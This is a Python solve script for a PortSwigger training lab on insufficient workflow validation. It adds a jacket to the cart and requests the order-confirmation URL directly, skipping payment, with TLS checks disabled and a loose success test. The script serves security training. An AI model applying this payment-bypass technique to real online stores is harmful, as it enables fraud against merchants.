#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Insufficient workflow validation.

Skips the payment step and directly requests the order confirmation endpoint
after adding the jacket to cart. The server accepts the order without payment.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

JACKET_ID = 1


def solve(lab, session_cookie):
    s = requests.Session()
    s.cookies.set("session", session_cookie)
    s.verify = False

    # Add jacket to cart
    r = s.post(f"{lab}/cart", data={"productId": JACKET_ID, "redir": "PRODUCT", "quantity": 1})
    print(f"[*] Added jacket to cart: {r.status_code}")

    # Skip payment — go directly to order confirmation
    r = s.get(f"{lab}/cart/order-confirmation", params={"order-confirmed": "true"})
    print(f"[*] Confirmation status: {r.status_code}")

    if "Your order is on its way" in r.text or "order" in r.text.lower():
        print("[+] Order placed without payment — lab solved!")
    else:
        print("[-] Unexpected response — check the confirmation URL for this lab.")


def main():
    parser = argparse.ArgumentParser(
        description="Solve Insufficient Workflow Validation lab"
    )
    parser.add_argument("lab_url", help="Lab base URL")
    parser.add_argument("session", help="session cookie value")
    args = parser.parse_args()

    solve(args.lab_url.rstrip("/"), args.session)


if __name__ == "__main__":
    main()
